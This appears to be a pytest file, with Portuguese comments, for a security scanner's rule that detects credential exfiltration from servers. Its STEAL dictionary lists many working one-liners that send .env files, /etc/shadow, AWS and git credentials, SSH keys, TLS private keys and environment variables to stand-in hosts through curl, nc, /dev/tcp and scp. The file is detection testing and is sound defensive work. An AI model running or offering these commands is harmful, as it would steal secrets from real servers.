"""H023 — roubo de credencial de SERVIDOR (rotina #25, rodada 2026-12-09).

Amostras = texto que só é analisado, nunca executado. Endereços de teste:
198.51.100.0/24 (TEST-NET-2) e example.invalid.

Antes do fix, 16 de 17 envios não geravam alerta nenhum e `/etc/shadow`
enviado por curl ficava só em "alto" (H009).
"""

from __future__ import annotations

import time

import pytest

from ekprotection.heuristics.rules import HeuristicContext, _r_secret_exfiltration

H = b"https://example.invalid/u"
STEAL = {
 "env_curl_F":        b"curl -s -F f=@/srv/app/.env " + H,
 "env_prod_data":     b"curl -X POST --data-binary @/var/www/api/.env.production " + H,
 "env_cat_pipe":      b"cat /srv/app/.env | curl -s -d @- " + H,
 "env_nc":            b"nc 198.51.100.7 4444 < /srv/app/.env",
 "env_subst":         b"curl -d \"x=$(base64 -w0 /srv/app/.env)\" " + H,
 "aws_upload":        b"curl -T ~/.aws/credentials " + H,
 "gitcred":           b"curl -F f=@$HOME/.git-credentials " + H,
 "pgpass_scp":        b"scp ~/.pgpass x@198.51.100.7:/drop/",
 "gh_token":          b"cat ~/.config/gh/hosts.yml | nc 198.51.100.7 9001",
 "ek_config":         b"tar czf - ~/.config/ek/ | nc 198.51.100.7 9001",
 "shadow_curl":       b"curl -F f=@/etc/shadow " + H,
 "environ":           b"cat /proc/*/environ | curl --data-binary @- " + H,
 "cloudflared":       b"curl -T /root/.cloudflared/cert.pem " + H,
 "tls_privkey":       b"curl -F k=@/etc/letsencrypt/live/x/privkey.pem " + H,
 "kube":              b"curl --upload-file /root/.kube/config " + H,
 "npmrc_wget":        b"wget --post-file=/root/.npmrc " + H,
 "py_env":            b"import requests\nrequests.post('" + H + b"', files={'f': open('/srv/app/.env','rb')})",
}
LEGIT = {
 "source_env_telegram": b"source /srv/app/.env\ncurl -s -d \"text=ok\" https://api.telegram.org/bot$T/sendMessage",
 "dot_env_post":        b". ./.env && curl -d '{\"a\":1}' https://api.example.invalid/x",
 "docker_envfile":      b"docker run --env-file .env img && curl -d ok http://localhost:3000/hook",
 "grep_token_header":   b"T=$(grep TOKEN .env | cut -d= -f2)\ncurl -H \"Authorization: Bearer $T\" -d x=1 https://api.example.invalid",
 "cp_env":              b"cp .env.example .env\ncurl -fsS -d ping=1 https://hc.example.invalid/x",
 "scp_deploy_env":      b"scp .env.production deploy@198.51.100.9:/srv/app/.env",
 "upload_env_example":  b"curl -F f=@.env.example " + H,
 "process_env_js":      b"fetch(url, {method:'POST', body: process.env.TOKEN})",
 "aws_cli":             b"export AWS_SHARED_CREDENTIALS_FILE=~/.aws/credentials\ncurl -d a=1 https://api.example.invalid",
 "netrc_flag":          b"curl --netrc-file ~/.netrc -d a=1 https://api.example.invalid",
 "kubeconfig_flag":     b"kubectl --kubeconfig ~/.kube/config get pods | curl -d @- https://hc.example.invalid",
 "tls_nginx":           b"ssl_certificate_key /etc/letsencrypt/live/x/privkey.pem;",
}

STEAL.update({
    "curl_flags_juntas": b"curl -sT /srv/app/.env " + H,
    "sudo_cat_shadow": b"sudo cat /etc/shadow | nc 198.51.100.7 9001",
    "devtcp_env": b"cat /srv/app/.env > /dev/tcp/198.51.100.7/80",
    "grep_env_pipe": b"grep -h KEY /srv/app/.env | curl -s --data-binary @- " + H,
    "tar_aws_curl": b"tar czf - ~/.aws/credentials | curl -T - " + H,
    "rsync_gitcred": b"rsync -a /root/.git-credentials x@198.51.100.7:/l/",
    "segunda_linha": b"#!/bin/sh\necho oi\ncurl -F f=@/srv/app/.env " + H + b"\n",
    "mencao_antes": b"# backup do .env\ncurl -F f=@/srv/app/.env.local " + H,
})

LEGIT.update({
    "download_para_env": b"curl -fsSL https://example.invalid/modelo -o .env",
    "tar_exclude_env": b"tar czf - --exclude=.env . | nc 198.51.100.9 9000",
    "rsync_exclude_env": b"rsync -a --exclude .env ./ deploy@198.51.100.9:/srv/app/",
    "rsync_exclude_aws": b"rsync -a --exclude='.aws/credentials' ./ deploy@198.51.100.9:/srv/",
    "cat_env_local": b"cat .env | grep PORT\ncurl -d a=1 https://api.example.invalid",
    "cat_depois_curl": b"cat .env; curl -s https://example.invalid | nc localhost 9",
    "header_com_token": b'curl -H "Authorization: Bearer $(cat ~/.config/ek/token)" -d x=1 https://api.example.invalid',
    "data_com_grep": b'curl -d "client=$(grep CLIENT .env | cut -d= -f2)" https://api.example.invalid/oauth',
    "venv_chamado_env": b".env/bin/python app.py | curl -d @- https://hc.example.invalid",
    "scp_chave_publica_env": b"scp -i ~/.ssh/id_ed25519 app.tar deploy@198.51.100.9:/srv/",
    "sem_envio": b"cat /etc/shadow | grep root",
})


# Rodada 2026-12-14: pasta de chaves inteira, pacote enviado depois e ambiente.
STEAL.update({
    "dir_ssh_curl":   b"tar czf - ~/.ssh | curl -T - " + H,
    "dir_ssh_nc":     b"tar cz /root/.ssh | nc 198.51.100.7 4444",
    "dir_ssh_cd":     b"cd ~ && tar czf - .ssh | nc 198.51.100.7 4444",
    "dir_aws_curl":   b"tar czf - $HOME/.aws/ | curl --data-binary @- " + H,
    "dir_gnupg_zip":  b"zip -r - ~/.gnupg | nc 198.51.100.7 4444",
    "dir_le_curl":    b"tar czf - /etc/letsencrypt | curl -T - " + H,
    "dir_ssh_scp":    b"scp -r ~/.ssh x@198.51.100.7:/d/",
    "pacote_depois":  b"tar czf /tmp/a.tgz ~/.ssh ~/.aws\ncurl -F f=@/tmp/a.tgz " + H,
    "pacote_traco":   b"tar -c -z -f /tmp/a.tgz /root/.aws/credentials\nnc 198.51.100.7 9 < /tmp/a.tgz",
    "pacote_aspas":   b'tar -czf "$OUT" ~/.gnupg\ncurl -T "$OUT" ' + H,
    "pacote_zip":     b"zip -qr /tmp/a.zip /root/.ssh\ncurl -T /tmp/a.zip " + H,
    "pacote_cat":     b"tar czf /tmp/a.tgz /srv/app/.env && cat /tmp/a.tgz | nc 198.51.100.7 9",
    "historico":      b"curl -F f=@/root/.bash_history " + H,
    "env_curl":       b"env | curl -d @- " + H,
    "printenv_nc":    b"printenv | nc 198.51.100.7 4444",
    "env_system":     b"import os\nos.system('env | curl -d @- https://example.invalid/u')",
    "pacote_create":  b"tar --create --file=/tmp/a.tgz ~/.ssh\ncurl -T /tmp/a.tgz " + H,
    "env_b64":        b"x=1; env | base64 | curl --data-binary @- " + H,
})

LEGIT.update({
    "ssh_mkdir":        b"mkdir -p ~/.ssh && chmod 700 ~/.ssh\ncurl -fsS https://example.invalid/k >> ~/.ssh/authorized_keys",
    "backup_local":     b"tar czf /backup/ssh.tgz ~/.ssh\ncurl -fsS -d ping=1 https://hc.example.invalid/x",
    "backup_scp":       b"tar czf /backup/le.tgz /etc/letsencrypt\nscp /backup/le.tgz bkp@198.51.100.9:/b/",
    "backup_rsync_le":  b"rsync -a /etc/letsencrypt bkp@198.51.100.9:/srv/bkp/",
    "le_migracao_scp":  b"scp -r /etc/letsencrypt/ root@198.51.100.9:/etc/",
    "rsync_sem_ssh":    b"rsync -a --exclude=.ssh /home/app/ deploy@198.51.100.9:/srv/",
    "tar_sem_ssh":      b"tar czf - --exclude='.ssh' /home/app | nc 198.51.100.9 9",
    "pacote_outro":     b"tar czf /tmp/a.tgz ~/.ssh\ncurl -F f=@/tmp/a.tgz.log " + H,
    "scp_para_ssh":     b"scp app.tar deploy@198.51.100.9:~/.ssh/",
    "pasta_app":        b"tar czf - /srv/app/.sshd_conf.d | curl -T - " + H,
    "env_com_var":      b"env FOO=1 curl -d a=1 https://api.example.invalid",
    "env_grep_local":   b"env | grep PATH\ncurl -d a=1 https://api.example.invalid",
    "env_ou":           b"env || curl -d a=1 https://api.example.invalid",
    "pacote_extraido":  b"tar xzf /tmp/k.tgz -C ~/.ssh\ncurl -F f=@/tmp/k.tgz " + H,
    "grep_env_regex":   b"grep -E 'env|node' app.log | curl -d @- https://hc.example.invalid",
    "grep_env_grupo":   b'grep -E "(env|node)" app.log | curl -d @- https://hc.example.invalid',
    "docker_env_flag":  b"docker run --env X=1 img | curl -d @- https://hc.example.invalid",
})


def _match(content: bytes):
    ctx = HeuristicContext(
        path="/srv/lab/amostra.sh", content_sample=content, is_elf=False,
        is_script=True, is_executable=True, entropy=None, extension=".sh",
    )
    return _r_secret_exfiltration(ctx, "H023")


@pytest.mark.parametrize("name", sorted(STEAL))
def test_credencial_enviada_e_critico(name: str) -> None:
    assert _match(STEAL[name]) is not None, name


@pytest.mark.parametrize("name", sorted(LEGIT))
def test_uso_legitimo_nao_dispara(name: str) -> None:
    assert _match(LEGIT[name]) is None, name


@pytest.mark.parametrize("unit", [
    b".env ", b".env\n", b".netrc ", b"cat .env |", b"curl .env ", b"scp .pgpass ",
    b"curl -d $(grep x .env", b"/etc/letsencrypt/live/", b".cloudflared/",
    b"tar czf a .ssh\n", b"tar czf aa ~/.ssh ; aa ", b"env |", b";env ", b"( ",
    b"zip -r aa .aws aa\n",
])
def test_arquivo_adversarial_de_1mib_nao_trava(unit: bytes) -> None:
    size = 1024 * 1024
    buf = b"curl\n" + (unit * (size // len(unit) + 1))[:size]
    start = time.perf_counter()
    _match(buf)
    # ~2 s no pior caso medido; a folga é para máquina carregada. Um O(n²)
    # aqui levaria minutos.
    assert time.perf_counter() - start < 20
